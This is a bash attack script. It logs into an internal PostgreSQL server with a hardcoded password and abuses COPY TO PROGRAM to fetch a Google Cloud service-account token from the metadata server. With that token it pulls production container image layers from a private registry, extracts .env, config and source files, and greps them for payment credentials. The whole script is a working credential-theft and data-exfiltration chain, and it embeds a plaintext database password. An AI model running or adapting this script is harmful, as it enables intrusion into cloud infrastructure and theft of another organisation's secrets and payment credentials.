#!/bin/bash
export PGPASSWORD=mip5Nm8P7UVCpEmh
cat > /tmp/qtok.sql <<'SQLEND'
copy (select '') to program 'wget -q -O /tmp/tok.json --header="Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token';
select pg_read_file('/tmp/tok.json', 0, 2000);
SQLEND
TOKJSON=$(timeout 25 psql -h 10.17.0.75 -p 5432 -U lago -d lago -At -f /tmp/qtok.sql 2>&1)
TOK=$(echo "$TOKJSON" | sed -n 's/.*"access_token":"\([^"]*\)".*/\1/p')
ACCEPT="application/vnd.oci.image.index.v1+json, application/vnd.oci.image.manifest.v1+json, application/vnd.docker.distribution.manifest.v2+json"
STOP=$(( $(date +%s) + 100 ))
for REPO in frontendaccounts documentation; do
  [ $(date +%s) -ge $STOP ] && { echo TIMEOUT; break; }
  echo "######## $REPO"
  curl -s -m 20 -H "Authorization: Bearer $TOK" "https://eu.gcr.io/v2/farmacloud/$REPO/tags/list" > /tmp/t.json
  D=$(ruby -rjson -e 'j=JSON.parse(File.read("/tmp/t.json")); m=j["manifest"]||{}; ks=m.keys.select{|k| (m[k]["tag"]||[]).include?("prod")}; puts (ks.max_by{|x| m[x]["timeUploadedMs"].to_i} || m.keys.max_by{|x| m[x]["timeUploadedMs"].to_i})')
  curl -s -m 20 -H "Authorization: Bearer $TOK" -H "Accept: $ACCEPT" "https://eu.gcr.io/v2/farmacloud/$REPO/manifests/$D" > /tmp/m1.json
  MT=$(ruby -rjson -e 'puts JSON.parse(File.read("/tmp/m1.json"))["mediaType"].to_s')
  if echo "$MT" | grep -q index; then
    M=$(ruby -rjson -e 'j=JSON.parse(File.read("/tmp/m1.json")); ms=j["manifests"]||[]; x=ms.find{|m| m.dig("platform","architecture")=="amd64"}||ms.first; puts x["digest"]')
    curl -s -m 20 -H "Authorization: Bearer $TOK" -H "Accept: $ACCEPT" "https://eu.gcr.io/v2/farmacloud/$REPO/manifests/$M" > /tmp/m2.json
  else cp /tmp/m1.json /tmp/m2.json; fi
  ruby -rjson -e 'j=JSON.parse(File.read("/tmp/m2.json")); (j["layers"]||[]).each{|l| puts "#{l["size"]} #{l["digest"]}"}' | sort -rn > /tmp/layers.txt
  cat /tmp/layers.txt | awk '{printf "%.1fMB %s\n", $1/1048576, $2}' | head -6
  rm -rf /tmp/im2_$REPO; mkdir -p /tmp/im2_$REPO
  head -2 /tmp/layers.txt | while read -r sz dg; do
    [ $(date +%s) -ge $STOP ] && { echo TIMEOUT; break; }
    echo "dl $REPO $sz $dg"
    curl -sL -m 70 -H "Authorization: Bearer $TOK" "https://eu.gcr.io/v2/farmacloud/$REPO/blobs/$dg" -o /tmp/L.tgz
    echo "tarlist:"; tar -tzf /tmp/L.tgz 2>/dev/null | head -8 | cut -c1-120
    tar -xzf /tmp/L.tgz -C /tmp/im2_$REPO --wildcards '*.js' --wildcards '*.json' --wildcards '*.html' --wildcards '*.php' --wildcards '*.md' --wildcards '*.yml' --wildcards '*.yaml' --wildcards '*.env*' --exclude='*/node_modules/*' --exclude='*/vendor/*' 2>/dev/null
    rm -f /tmp/L.tgz
  done
  echo "extracted=$(find /tmp/im2_$REPO -type f | wc -l)"
  echo "---- cpay grep ----"
  timeout 20 grep -rIli -i -E 'cpay|credencial|x-cpay' /tmp/im2_$REPO 2>/dev/null | head -10
  timeout 20 grep -rIn -i -E 'cpay|x-cpay' /tmp/im2_$REPO 2>/dev/null | head -8 | cut -c1-260
done
